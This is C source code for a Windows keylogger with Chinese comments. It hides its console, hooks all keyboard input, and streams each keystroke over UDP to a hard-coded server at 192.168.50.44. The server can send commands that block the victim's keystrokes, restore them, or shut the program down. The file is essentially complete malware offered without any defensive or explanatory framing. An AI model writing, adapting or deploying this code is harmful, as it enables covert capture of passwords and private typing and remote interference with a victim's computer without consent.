
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <winsock2.h>
#pragma comment(lib, "ws2_32.lib")

#define SERVER_PORT 6699
#define BUFFER_SIZE 1024
bool flag = 0;
WSADATA wsaData;
SOCKET clientSocket;
struct sockaddr_in serverAddr;
// 发送
char sendBuffer[BUFFER_SIZE];
// 接受
char recvBuffer[BUFFER_SIZE];
int serverAddrLen = sizeof(serverAddr);
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
	if (nCode >= 0) {
		PKBDLLHOOKSTRUCT p = (PKBDLLHOOKSTRUCT)lParam;
		if (wParam == WM_KEYDOWN) {
			// 发送数据到服务器
			strcpy(sendBuffer, "Key down:");
			if (p->vkCode == 13) {
				sendBuffer[9] = '\n';
			} else {
				sendBuffer[9] = (char)p->vkCode;
			}
			int sendResult = sendto(clientSocket, sendBuffer, strlen(sendBuffer), 0,
				(struct sockaddr*)&serverAddr, sizeof(serverAddr));
//			printf("%s\n", sendBuffer);
			if (flag) {
				return -1;
			}
		}
	}
	return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int main() {
	FreeConsole();
	// 初始化Winsock
	if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
		printf("WSAStartup failed\n");
		return 1;
	}

	// 创建UDP套接字
	clientSocket = socket(AF_INET, SOCK_DGRAM, 0);
	if (clientSocket == INVALID_SOCKET) {
		printf("Socket creation failed\n");
		WSACleanup();
		return 1;
	}

	// 设置服务器地址
	memset(&serverAddr, 0, sizeof(serverAddr));
	serverAddr.sin_family = AF_INET;
	serverAddr.sin_port = htons(SERVER_PORT);
	serverAddr.sin_addr.s_addr = inet_addr("192.168.50.44"); // 默认连接本地服务器

	//创建键盘钩子
	HHOOK hhkLowLevelKybd = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
	MSG msg;
	while (1) {
		// 获取键盘信息
		GetMessage(&msg, NULL, 0, 0);
		TranslateMessage(&msg);
		DispatchMessage(&msg);
		// 接收服务器响应
		int recvResult = recvfrom(clientSocket, recvBuffer, BUFFER_SIZE, 0,
			(struct sockaddr*)&serverAddr, &serverAddrLen);
		if (recvResult != SOCKET_ERROR) {
			recvBuffer[recvResult] = '\0';
			if (strcmp(recvBuffer, "close") == 0) {
				break;
			} else if (strcmp(recvBuffer, "fixed") == 0) {
				flag = 1;
			} else if (strcmp(recvBuffer, "active") == 0) {
				flag = 0;
			}
		}
	}

	// 清理资源
	closesocket(clientSocket);
	WSACleanup();
	return 0;
}

